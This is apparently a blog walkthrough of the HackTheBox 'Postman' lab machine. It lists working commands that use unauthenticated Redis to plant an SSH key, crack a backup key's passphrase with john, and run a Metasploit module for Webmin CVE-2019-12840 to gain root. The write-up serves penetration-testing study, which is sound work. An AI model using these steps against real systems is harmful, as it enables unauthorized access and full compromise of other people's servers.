---
title: "Hackthebox Postman Walkthrough"
description: "Hackthebox Postman Walkthrough"
date: 2026-11-02 14:05:02 +0530
categories: [Walkthrough]
tags: [hackthebox,Postman,Walkthrough,Linux]
image :
    path : /assets/img/postman/banner.png
---

- Postman is a Linux Easy Level Machine . an unauthenticated Redis lets me write my SSH key into the redis user's authorized_keys , a leftover encrypted private key cracks to give me Matt , and an old Webmin running as root finishes it off with an authenticated RCE .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.2.1 --min-rate=5000 -oN postman.nmap

22/tcp    open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp    open  http    Apache httpd 2.4.29
6379/tcp  open  redis   Redis key-value store 4.0.9
10000/tcp open  http    MiniServ 1.910 (Webmin httpd)
```

- Redis on `6379` with `protected-mode no` and no auth required , plus a Webmin on `10000` . Redis first .

![](/assets/img/postman/20260120065550.png)
![](/assets/img/postman/20260120065111.png)
![](/assets/img/postman/20260120065124.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- unauthenticated Redis is a classic RCE : i can abuse `CONFIG SET dir` / `dbfilename` to write arbitrary files as the redis user . the cleanest is to drop my own SSH public key into redis's `.ssh/authorized_keys` .

```
$ ssh-keygen -t rsa -f redis_key
$ (echo -e "\n\n"; cat redis_key.pub; echo -e "\n\n") > padded_key.txt
$ cat padded_key.txt | redis-cli -h 10.129.2.1 -x set crackit
10.129.2.1:6379> CONFIG SET dir /var/lib/redis/.ssh
10.129.2.1:6379> CONFIG SET dbfilename "authorized_keys"
10.129.2.1:6379> SAVE
```

- now i SSH in as `redis` , and the user flag in Matt's home is readable .

```
$ ssh -i redis_key redis@10.129.2.1
redis@Postman:~$ cat /home/Matt/user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- linpeas flags `/opt/id_rsa.bak` , an encrypted RSA private key owned by Matt . i crack its passphrase .

```
$ john --wordlist=rockyou.txt hash.txt
computer2008     (?)
```

- the key itself won't SSH ( the box rejects it ) , but the passphrase is reused as Matt's login password . i just `su` to Matt locally .

```
redis@Postman:/tmp$ su Matt
Password: computer2008
Matt@Postman:~$ cat user.txt
```

- for root , the Webmin `1.910` on port 10000 runs as root and is vulnerable to `CVE-2019-12840` , an authenticated RCE in the package-update feature . Matt's credentials log straight into Webmin , so i fire the metasploit module .

```
msf exploit(linux/http/webmin_packageup_rce) > set USERNAME Matt
msf exploit(linux/http/webmin_packageup_rce) > set PASSWORD computer2008
msf exploit(linux/http/webmin_packageup_rce) > set SSL true
msf > exploit
whoami
root
cat /root/root.txt
```

- Postman done . unauthenticated Redis for the initial write , a cracked backup key reused as a password , and an old root-running Webmin for the final RCE .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
